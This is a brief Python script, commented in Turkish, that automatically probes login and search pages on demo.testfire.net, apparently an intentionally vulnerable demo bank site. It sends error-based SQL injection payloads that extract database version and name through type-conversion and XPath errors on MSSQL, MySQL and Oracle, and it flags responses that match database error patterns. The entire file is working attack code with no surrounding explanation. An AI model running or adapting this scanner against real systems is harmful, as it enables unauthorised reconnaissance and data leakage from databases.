import urllib.request, urllib.parse, re

base = "http://demo.testfire.net"
paths = ["/login.jsp", "/search.jsp", "/bank/login.aspx"]

# Hata tabanlı SQLi payload varyantları (yıkıcı değil, sadece okuma/hata tetikleme)
payloads = [
    "' AND 1=CONVERT(int, @@version)--",
    "' AND 1=CAST((SELECT @@version) AS int)--",
    "\" AND 1=CONVERT(int, DB_NAME())--",
    "') AND 1=CONVERT(int, @@version)--",
    "1' AND extractvalue(1,concat(0x7e,version()))--",
    "1 AND 1=utl_inaddr.get_host_name((SELECT banner FROM v$version WHERE rownum=1))--",
]

params = ["username", "password", "query", "name", "id", "q"]

err_patterns = [
    r"SQL syntax", r"mysql_fetch", r"ORA-\d{5}", r"Microsoft OLE DB",
    r"Unclosed quotation", r"SQLServer JDBC", r"PostgreSQL.*ERROR",
    r"syntax error at or near", r"quoted string not properly terminated",
    r"XPATH syntax error", r"extractvalue", r"ODBC SQL Server Driver",
]

for path in paths:
    for p in params:
        for pl in payloads:
            url = base + path + "?" + urllib.parse.urlencode({p: pl})
            try:
                req = urllib.request.Request(url, headers={"User-Agent":"sec-test"})
                with urllib.request.urlopen(req, timeout=10) as r:
                    body = r.read().decode("utf-8", "ignore")
                for pat in err_patterns:
                    if re.search(pat, body, re.I):
                        print(f"[HIT] {url} -> {pat}")
                        break
            except Exception as e:
                print(f"[REQ-ERR] {url} -> {e}")
